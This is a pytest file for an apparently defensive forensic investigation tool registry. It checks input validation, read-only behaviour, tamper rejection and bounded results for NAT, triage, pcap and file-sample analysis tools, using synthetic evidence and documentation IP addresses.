from copy import deepcopy
from hashlib import sha256
import json
from pathlib import Path
import struct
from types import SimpleNamespace

import pytest

from app.domain.investigation_runs import ToolOutcome

from app.core.io_paths import io_path
from app.core.paths import RuntimePaths
from app.services.case_read import (
    list_audit_events,
    list_commands,
    list_evidence,
    list_tasks,
    read_graph,
)
from app.services.agent_tools import run_agent_tool
from app.services.cases import create_case_workspace
from app.services.evidence_bundle import (
    EvidenceBundleHygieneError,
    EvidenceBundleLimitError,
)
from app.services.evtx_events import EvtxConversionResult
from app.services.investigation_tools import (
    InvestigationToolRegistry,
    ToolInputInvalid,
    ToolNotFound,
    WINDOWS_COMMAND_MAX_TIMEOUT_SECONDS,
    _windows_evtx_authentication_model_details,
)
from app.services.log_import import import_evidence_path, import_pasted_text
from app.services.tasks import create_task


CASE_ID = "CASE-20260714-DURABLE-TOOLS"


@pytest.fixture()
def case_runtime(tmp_path: Path) -> RuntimePaths:
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        CASE_ID,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-002"},
    )
    return runtime


def _stub_command_result(
    runtime: RuntimePaths,
    *,
    stdout: bytes,
    stderr: bytes = b"",
) -> tuple[SimpleNamespace, Path, Path]:
    command_id = "CMD-PREVIEW-0001"
    command_dir = runtime.case_dir(CASE_ID) / "evidence" / "commands"
    command_dir.mkdir(parents=True, exist_ok=True)
    stdout_path = command_dir / f"{command_id}.stdout.txt"
    stderr_path = command_dir / f"{command_id}.stderr.txt"
    evidence_path = command_dir / f"{command_id}.evidence.json"
    stdout_path.write_bytes(stdout)
    stderr_path.write_bytes(stderr)
    evidence_path.write_bytes(b'{"kind":"command"}')
    return (
        SimpleNamespace(
            command_id=command_id,
            exit_code=0,
            output_sha256=sha256(stdout + stderr).hexdigest(),
            stdout_abs_path=str(stdout_path),
            stderr_abs_path=str(stderr_path),
            evidence_abs_path=str(evidence_path),
            stdout_rel_path=runtime.rel_to_home(stdout_path).as_posix(),
            stderr_rel_path=runtime.rel_to_home(stderr_path).as_posix(),
            evidence_rel_path=runtime.rel_to_home(evidence_path).as_posix(),
            evidence_id="EV-COMMAND-PREVIEW-0001",
            audit_id="AUD-COMMAND-PREVIEW-0001",
        ),
        stdout_path,
        stderr_path,
    )


def _execute_stubbed_command(
    runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
    *,
    stdout: bytes,
    stderr: bytes = b"",
) -> tuple[ToolOutcome, Path, Path]:
    from app.services import investigation_tools

    result, stdout_path, stderr_path = _stub_command_result(
        runtime,
        stdout=stdout,
        stderr=stderr,
    )
    monkeypatch.setattr(
        investigation_tools,
        "execute_command",
        lambda **_kwargs: result,
    )
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "windows_command_execute",
        "1.0.0",
        {"command_text": "Write-Output preview"},
    )
    outcome = registry.execute(
        "windows_command_execute",
        "1.0.0",
        CASE_ID,
        arguments,
    )
    return outcome, stdout_path, stderr_path


def test_registry_contains_only_phase1_durable_tools(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)

    assert [item.name for item in registry.manifest()] == [
        "case_status_read",
        "evidence_search",
        "ioc_candidate_promote",
        "evidence_excerpt_share",
        "staged_attachment_list",
        "evidence_import_staged",
        "evidence_import_staged_batch",
        "confirmation_request",
        "confirmation_status_read",
        "notebook_summary",
        "timeline_read",
        "traceability_read",
        "investigation_review_generate",
        "final_report_draft_generate",
        "final_report_export",
        "case_evidence_bundle_generate",
        "windows_command_execute",
        "claim_propose",
        "graph_hypothesis_commit",
        "task_create",
        "task_block",
        "task_resume",
        "task_transition",
        "customer_request_pack_generate",
        "nat_trace_analyze",
        "triage_correlation_analyze",
        "pcap_analyze",
        "pcap_protocol_analyze",
        "web_log_analyze",
        "linux_triage_analyze",
        "persistence_analyze",
        "windows_evtx_parse",
        "windows_event_analyze",
        "file_sample_analyze",
        "safe_archive_inventory",
        "dns_log_analyze",
        "windows_host_collect",
        "windows_persistence_collect",
        "windows_authenticode_analyze",
        "image_ocr_analyze",
        "registry_hive_analyze",
        "yara_x_scan",
    ]
    assert all(item.version == "1.0.0" for item in registry.manifest())
    assert "scenario_load" not in [item.name for item in registry.manifest()]
    assert all(item.input_schema.get("additionalProperties") is False for item in registry.manifest())
    assert all("status" in item.output_schema.get("properties", {}) for item in registry.manifest())
    assert all(definition.output_model is ToolOutcome for definition in registry._definitions)


def test_registry_rejects_unknown_fields_and_invalid_report_variant(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)

    with pytest.raises(ToolInputInvalid):
        registry.validate("case_status_read", "1.0.0", {"case_id": "client-controlled"})
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "ioc_candidate_promote",
            "1.0.0",
            {
                "evidence_id": "EV-TEST",
                "ioc_type": "ipv6",
                "value": "2001:db8::1",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "ioc_candidate_promote",
            "1.0.0",
            {
                "evidence_id": "EV-TEST",
                "ioc_type": "ipv4",
                "value": " 203.0.113.23",
                "node_id": "NODE-CALLER-CONTROLLED",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "customer_request_pack_generate",
            "1.0.0",
            {"output_path": "C:/customer/request-pack.md"},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate("final_report_draft_generate", "1.0.0", {"variant": "pdf"})
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "final_report_export",
            "1.0.0",
            {"variant": "brief", "format": "markdown"},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "final_report_export",
            "1.0.0",
            {
                "variant": "brief",
                "format": "pdf",
                "output_path": "C:/customer/report.pdf",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "timeline_read",
            "1.0.0",
            {"evidence_ids": ["EV-ONE", "EV-ONE"]},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "start_time": "2026-07-10T00:00:00",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "start_time": "2026-07-11T00:00:00+00:00",
                "end_time": "2026-07-10T00:00:00+00:00",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "traceability_read",
            "1.0.0",
            {"evidence_ids": ["EV-ONE", "EV-ONE"]},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "traceability_read",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "limit_per_relation": 26,
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "traceability_read",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "edge_id": "EDGE-CLIENT-CONTROLLED",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "case_evidence_bundle_generate",
            "1.0.0",
            {"case_id": CASE_ID},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate("evidence_search", "1.0.0", {"query": "x", "limit": 51})
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "nat_trace_analyze",
            "1.0.0",
            {"evidence_ids": ["EV-ONE"]},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "nat_trace_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE", "EV-ONE"],
                "foreign_ioc": "203.0.113.23",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "triage_correlation_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "ioc_ipv4s": ["203.0.113.23", "203.0.113.23"],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "pcap_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "filters": [
                    {
                        "filter_id": "bad-port-combination",
                        "src_port": 21831,
                        "any_port": 443,
                    }
                ],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE", "EV-ONE"],
                "assume_year": 2026,
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "assume_year": 2101,
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE", "EV-ONE"],
                "assume_year": 2026,
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "assume_year": 1969,
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "persistence_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "indicator_hints": [
                    {
                        "indicator_id": "duplicate",
                        "kind": "ipv4",
                        "value": "203.0.113.23",
                    },
                    {
                        "indicator_id": "duplicate",
                        "kind": "process_name",
                        "value": "svhost.exe",
                    },
                ],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "event_id_hints": [4625, 4625],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "event_id_hints": ["4625"],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "file_sample_analyze",
            "1.0.0",
            {
                "evidence_id": "EV-ONE",
                "path": "C:/caller-controlled/sample.exe",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "query_hints": [
                    {
                        "hint_id": "noncanonical",
                        "kind": "domain",
                        "value": "Upper.Example.Test.",
                    }
                ],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "path": "C:/caller-controlled/dns.csv",
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "pcap_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "filters": [
                    {
                        "filter_id": "noncanonical-ipv6",
                        "ip_address": "2001:0db8::1",
                    }
                ],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "triage_correlation_analyze",
            "1.0.0",
            {
                "evidence_ids": ["EV-ONE"],
                "ioc_ipv4s": ["203.0.113.23/32"],
            },
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "nat_trace_analyze",
            "1.0.0",
            {
                "evidence_ids": [f"EV-{index}" for index in range(21)],
                "foreign_ioc": "203.0.113.23",
            },
        )
    duplicate = {
        "attachment_id": "ATT-" + "A" * 32,
        "source_type": "generic_log",
    }
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "evidence_import_staged_batch",
            "1.0.0",
            {"items": [duplicate, duplicate]},
        )
    too_many = [
        {
            "attachment_id": f"ATT-{index:032X}",
            "source_type": "generic_log",
        }
        for index in range(9)
    ]
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "evidence_import_staged_batch",
            "1.0.0",
            {"items": too_many},
        )
    batch_manifest = next(
        item
        for item in registry.manifest()
        if item.name == "evidence_import_staged_batch"
    )
    assert batch_manifest.input_schema["properties"]["items"]["maxItems"] == 8
    single_import_manifest = next(
        item
        for item in registry.manifest()
        if item.name == "evidence_import_staged"
    )
    assert "packet_capture" in single_import_manifest.input_schema["properties"][
        "source_type"
    ]["enum"]
    assert "packet_capture" in batch_manifest.input_schema["$defs"][
        "EvidenceImportStagedInput"
    ]["properties"]["source_type"]["enum"]
    assert "file_sample" in single_import_manifest.input_schema["properties"][
        "source_type"
    ]["enum"]
    assert "file_sample" in batch_manifest.input_schema["$defs"][
        "EvidenceImportStagedInput"
    ]["properties"]["source_type"]["enum"]


def test_customer_request_pack_generate_returns_two_portable_artifacts_and_no_fact_side_effect(
    tmp_path: Path,
):
    case_id = "CASE-20260728-RUNTIME-REQUEST-PACK"
    runtime = RuntimePaths.from_home(tmp_path)
    workspace = create_case_workspace(
        runtime,
        case_id,
        "Runtime Request Pack",
        "Synthetic Lab",
    )
    create_task(
        workspace.case_dir_abs,
        case_id,
        "Collect synthetic router session logs",
        status="waiting_customer",
        priority=90,
        blocker_reason="Need customer-provided router session logs.",
        source="manual",
    )
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "commands": list_commands(runtime, case_id),
        "evidence": list_evidence(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)

    outcome = registry.execute(
        "customer_request_pack_generate",
        "1.0.0",
        case_id,
        registry.validate("customer_request_pack_generate", "1.0.0", {}),
        runtime_tool_call_id="AGTC-REQUEST-PACK-0001",
    )

    assert outcome.status.value == "completed"
    assert outcome.details == {
        "content_type": "customer_request_pack",
        "schema_version": "traceusb.customer_request_pack.v1",
        "item_count": 1,
        "structured_field_action_count": 0,
        "warning_count": 0,
        "advisory_only": True,
        "confirmed_fact": False,
        "creates_evidence": False,
        "creates_claim": False,
        "writes_graph": False,
        "writes_tasks": False,
    }
    assert outcome.evidence_refs == []
    assert len(outcome.artifact_refs) == 2
    assert {item.kind for item in outcome.artifact_refs} == {
        "customer_request_pack_markdown",
        "customer_request_pack_json",
    }
    for artifact in outcome.artifact_refs:
        path = runtime.abs_from_rel(artifact.rel_path)
        path.resolve().relative_to(workspace.case_dir_abs.resolve())
        assert path.is_file()
        assert sha256(path.read_bytes()).hexdigest() == artifact.sha256
    assert len(outcome.audit_refs) == 1
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": True,
        "writes_audit": True,
        "calls_llm": False,
        "executes_command": False,
    }
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_commands(runtime, case_id) == before["commands"]
    assert list_evidence(runtime, case_id) == before["evidence"]
    previous_audit_ids = {audit["audit_id"] for audit in before["audits"]}
    new_audits = [
        item
        for item in list_audit_events(runtime, case_id)
        if item["audit_id"] not in previous_audit_ids
    ]
    assert len(new_audits) == 1
    assert new_audits[0]["action_type"] == "report.request_pack.saved"


def test_windows_command_timeout_uses_shared_strict_upper_bound(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)

    assert WINDOWS_COMMAND_MAX_TIMEOUT_SECONDS == 180
    accepted = registry.validate(
        "windows_command_execute",
        "1.0.0",
        {"command_text": "Write-Output ok", "timeout_seconds": 180},
    )
    assert accepted.timeout_seconds == 180
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "windows_command_execute",
            "1.0.0",
            {"command_text": "Write-Output late", "timeout_seconds": 181},
        )


def test_nat_trace_analyze_returns_bounded_evidence_scoped_read_only_result(
    tmp_path: Path,
):
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        "CASE-20260725-NAT-ANALYZE",
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    evidence = list_evidence(runtime, "CASE-20260725-NAT-ANALYZE")
    evidence_ids = [
        item["evidence_id"]
        for item in evidence
        if item["source_type"] in {"firewall_log", "router_nat", "dhcp_inventory"}
    ]
    before = {
        "tasks": list_tasks(runtime, "CASE-20260725-NAT-ANALYZE"),
        "graph": read_graph(runtime, "CASE-20260725-NAT-ANALYZE"),
        "audits": list_audit_events(runtime, "CASE-20260725-NAT-ANALYZE"),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "nat_trace_analyze",
        "1.0.0",
        {
            "evidence_ids": evidence_ids,
            "foreign_ioc": "203.0.113.23",
            "public_egress_ip": "203.0.113.10",
            "router_interface": "10.10.0.1",
            "time_window_minutes": 5,
        },
    )
    outcome = registry.execute(
        "nat_trace_analyze",
        "1.0.0",
        "CASE-20260725-NAT-ANALYZE",
        arguments,
        runtime_tool_call_id="AGTC-NAT-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    assert outcome.details["schema_version"] == "traceusb.nat_trace_analysis.v1"
    assert outcome.details["match_count"] == 1
    assert outcome.details["matches"][0]["downstream_host_ip"] == "192.168.50.23"
    assert outcome.details["matches"][0]["confidence"] == "high"
    assert outcome.details["source_tool_call_id"] == "AGTC-NAT-ANALYZE"
    assert "raw_rows" not in json.dumps(outcome.details)
    assert sorted(outcome.evidence_refs) == sorted(
        outcome.details["consumed_evidence_ids"]
    )
    assert list_tasks(runtime, "CASE-20260725-NAT-ANALYZE") == before["tasks"]
    assert read_graph(runtime, "CASE-20260725-NAT-ANALYZE") == before["graph"]
    assert list_audit_events(runtime, "CASE-20260725-NAT-ANALYZE") == before["audits"]


def test_nat_trace_analyze_rejects_tampered_requested_evidence(tmp_path: Path):
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        "CASE-20260725-NAT-TAMPER",
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    evidence = list_evidence(runtime, "CASE-20260725-NAT-TAMPER")
    scoped = [
        item
        for item in evidence
        if item["source_type"] in {"firewall_log", "router_nat", "dhcp_inventory"}
    ]
    runtime.abs_from_rel(scoped[0]["stored_rel_path"]).write_text(
        "tampered\n",
        encoding="utf-8",
    )
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "nat_trace_analyze",
        "1.0.0",
        {
            "evidence_ids": [item["evidence_id"] for item in scoped],
            "foreign_ioc": "203.0.113.23",
        },
    )
    outcome = registry.execute(
        "nat_trace_analyze",
        "1.0.0",
        "CASE-20260725-NAT-TAMPER",
        arguments,
        runtime_tool_call_id="AGTC-NAT-TAMPER",
    )

    assert outcome.status.value == "failed"
    assert outcome.error_code == "nat_trace_evidence_invalid"
    assert outcome.evidence_refs == []
    assert outcome.details["confirmed_fact"] is False


def test_nat_trace_analyze_rejects_noncanonical_or_mapping_source_evidence(
    tmp_path: Path,
):
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        "CASE-20260725-NAT-SOURCE",
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    unsupported = next(
        item
        for item in list_evidence(runtime, "CASE-20260725-NAT-SOURCE")
        if item["source_type"]
        not in {"firewall_log", "router_nat", "dhcp_inventory"}
    )
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "nat_trace_analyze",
        "1.0.0",
        {
            "evidence_ids": [unsupported["evidence_id"]],
            "foreign_ioc": "203.0.113.23",
        },
    )
    outcome = registry.execute(
        "nat_trace_analyze",
        "1.0.0",
        "CASE-20260725-NAT-SOURCE",
        arguments,
        runtime_tool_call_id="AGTC-NAT-SOURCE",
    )

    assert outcome.status.value == "failed"
    assert outcome.error_code == "nat_trace_source_type_invalid"
    assert outcome.evidence_refs == []
    assert outcome.details["unsupported_source_evidence_ids"] == [
        unsupported["evidence_id"]
    ]


def test_triage_correlation_analyze_is_evidence_scoped_bounded_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260725-TRIAGE-ANALYZE"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    scoped = [
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"]
        in {"windows_netstat", "windows_process", "windows_processes"}
    ]
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "triage_correlation_analyze",
        "1.0.0",
        {
            "evidence_ids": [item["evidence_id"] for item in scoped],
            "ioc_ipv4s": ["203.0.113.23"],
        },
    )
    outcome = registry.execute(
        "triage_correlation_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-TRIAGE-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    assert (
        outcome.details["schema_version"]
        == "traceusb.triage_correlation_analysis.v1"
    )
    assert outcome.details["match_count"] >= 1
    match = outcome.details["matches"][0]
    assert match["host_ip"] == "192.168.50.23"
    assert match["remote_ip"] == "203.0.113.23"
    assert match["process_id"] == "4104"
    assert match["confidence"] == "high"
    assert set(match["evidence_refs"]).issubset(set(outcome.evidence_refs))
    assert outcome.details["ioc_values_are_query_hints"] is True
    assert outcome.details["source_tool_call_id"] == "AGTC-TRIAGE-ANALYZE"
    serialized = json.dumps(outcome.details)
    assert "raw_rows" not in serialized
    assert "graph_node_ids" not in serialized
    assert "graph_edge_ids" not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]


def test_triage_correlation_analyze_no_match_is_coverage_limited_observation(
    tmp_path: Path,
):
    case_id = "CASE-20260725-TRIAGE-NO-MATCH"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    scoped = [
        item["evidence_id"]
        for item in list_evidence(runtime, case_id)
        if item["source_type"] == "windows_netstat"
    ]
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "triage_correlation_analyze",
        "1.0.0",
        {"evidence_ids": scoped, "ioc_ipv4s": ["203.0.113.250"]},
    )
    outcome = registry.execute(
        "triage_correlation_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-TRIAGE-NO-MATCH",
    )

    assert outcome.status.value == "completed"
    assert outcome.details["match_count"] == 0
    assert outcome.details["coverage_limited_to_requested_evidence"] is True
    assert any(
        item["type"] == "no_ioc_connection_match"
        for item in outcome.details["blockers"]
    )


def test_triage_correlation_analyze_rejects_tamper_and_wrong_source(
    tmp_path: Path,
):
    case_id = "CASE-20260725-TRIAGE-REJECT"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    evidence = list_evidence(runtime, case_id)
    netstat = next(
        item for item in evidence if item["source_type"] == "windows_netstat"
    )
    unsupported = next(
        item
        for item in evidence
        if item["source_type"]
        not in {"windows_netstat", "windows_process", "windows_processes"}
    )
    registry = InvestigationToolRegistry(runtime)
    unsupported_input = registry.validate(
        "triage_correlation_analyze",
        "1.0.0",
        {
            "evidence_ids": [unsupported["evidence_id"]],
            "ioc_ipv4s": ["203.0.113.23"],
        },
    )
    unsupported_outcome = registry.execute(
        "triage_correlation_analyze",
        "1.0.0",
        case_id,
        unsupported_input,
        runtime_tool_call_id="AGTC-TRIAGE-WRONG-SOURCE",
    )
    assert unsupported_outcome.status.value == "failed"
    assert (
        unsupported_outcome.error_code
        == "triage_correlation_source_type_invalid"
    )

    runtime.abs_from_rel(netstat["stored_rel_path"]).write_text(
        "tampered\n",
        encoding="utf-8",
    )
    tampered_input = registry.validate(
        "triage_correlation_analyze",
        "1.0.0",
        {
            "evidence_ids": [netstat["evidence_id"]],
            "ioc_ipv4s": ["203.0.113.23"],
        },
    )
    tampered_outcome = registry.execute(
        "triage_correlation_analyze",
        "1.0.0",
        case_id,
        tampered_input,
        runtime_tool_call_id="AGTC-TRIAGE-TAMPER",
    )
    assert tampered_outcome.status.value == "failed"
    assert (
        tampered_outcome.error_code
        == "triage_correlation_evidence_invalid"
    )


def _runtime_pcap_bytes() -> bytes:
    ethernet = (
        b"\x00\x11\x22\x33\x44\x55"
        + b"\x66\x77\x88\x99\xaa\xbb"
        + b"\x08\x00"
    )
    ip_header = struct.pack(
        "!BBHHHBBH4s4s",
        0x45,
        0,
        40,
        1,
        0,
        64,
        6,
        0,
        bytes([192, 0, 2, 10]),
        bytes([203, 0, 113, 23]),
    )
    tcp_header = struct.pack("!HH", 21831, 443) + b"\x00" * 16
    packet = ethernet + ip_header + tcp_header
    return (
        b"\xd4\xc3\xb2\xa1"
        + struct.pack("<HHIIII", 2, 4, 0, 0, 65535, 1)
        + struct.pack("<IIII", 1_700_000_000, 123456, len(packet), len(packet))
        + packet
    )


def test_pcap_analyze_is_evidence_scoped_bounded_and_read_only(tmp_path: Path):
    case_id = "CASE-20260726-PCAP-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    capture = tmp_path / "capture.pcap"
    capture.write_bytes(_runtime_pcap_bytes())
    imported = import_evidence_path(runtime, case_id, capture, "packet_capture")
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "pcap_analyze",
        "1.0.0",
        {
            "evidence_ids": [imported.evidence_id],
            "filters": [
                {
                    "filter_id": "target-ip",
                    "ip_address": "203.0.113.23",
                    "ip_direction": "destination",
                    "dst_port": 443,
                    "protocol": "tcp",
                },
                {
                    "filter_id": "no-hit",
                    "ip_network": "198.51.100.0/24",
                },
            ],
        },
    )
    outcome = registry.execute(
        "pcap_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-PCAP-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    assert outcome.details["schema_version"] == "traceusb.pcap_analysis.v1"
    assert outcome.details["match_count"] == 1
    assert outcome.details["filter_results"][0]["match_count"] == 1
    assert outcome.details["filter_results"][1]["match_count"] == 0
    assert outcome.details["coverage"][0]["capture_start"] == (
        "2023-11-14T22:13:20.123456000Z"
    )
    assert outcome.details["payload_not_inspected"] is True
    assert outcome.details["no_match_is_not_historical_absence"] is True
    assert outcome.details["source_tool_call_id"] == "AGTC-PCAP-ANALYZE"
    assert outcome.evidence_refs == [imported.evidence_id]
    serialized = json.dumps(outcome.details)
    assert "raw_packet" not in serialized
    assert "payload" not in serialized.replace('"payload_not_inspected"', "")
    assert str(capture) not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]


def test_pcap_analyze_rejects_tamper_and_wrong_source(tmp_path: Path):
    case_id = "CASE-20260726-PCAP-REJECT"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    capture = tmp_path / "capture.pcap"
    capture.write_bytes(_runtime_pcap_bytes())
    imported = import_evidence_path(runtime, case_id, capture, "packet_capture")
    unsupported = next(
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"] != "packet_capture"
    )
    registry = InvestigationToolRegistry(runtime)
    wrong_source_input = registry.validate(
        "pcap_analyze",
        "1.0.0",
        {
            "evidence_ids": [unsupported["evidence_id"]],
            "filters": [{"filter_id": "target", "dst_port": 443}],
        },
    )
    wrong_source_outcome = registry.execute(
        "pcap_analyze",
        "1.0.0",
        case_id,
        wrong_source_input,
        runtime_tool_call_id="AGTC-PCAP-WRONG-SOURCE",
    )
    assert wrong_source_outcome.status.value == "failed"
    assert wrong_source_outcome.error_code == "pcap_source_type_invalid"

    runtime.abs_from_rel(
        next(
            item["stored_rel_path"]
            for item in list_evidence(runtime, case_id)
            if item["evidence_id"] == imported.evidence_id
        )
    ).write_bytes(b"tampered")
    tampered_input = registry.validate(
        "pcap_analyze",
        "1.0.0",
        {
            "evidence_ids": [imported.evidence_id],
            "filters": [{"filter_id": "target", "dst_port": 443}],
        },
    )
    tampered_outcome = registry.execute(
        "pcap_analyze",
        "1.0.0",
        case_id,
        tampered_input,
        runtime_tool_call_id="AGTC-PCAP-TAMPER",
    )
    assert tampered_outcome.status.value == "failed"
    assert tampered_outcome.error_code == "pcap_evidence_invalid"


def test_file_sample_analyze_is_evidence_scoped_bounded_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260728-FILE-SAMPLE-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    sample = tmp_path / "sample.bin"
    payload = (
        b"\x00\xffSAMPLE_RAW_MARKER\x00"
        b"https://update.example.test/a 203.0.113.23\x00"
    )
    sample.write_bytes(payload)
    imported = import_evidence_path(
        runtime,
        case_id,
        sample,
        "file_sample",
    )
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "file_sample_analyze",
        "1.0.0",
        {"evidence_id": imported.evidence_id},
    )
    outcome = registry.execute(
        "file_sample_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-FILE-SAMPLE-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert not any(outcome.side_effects.model_dump().values())
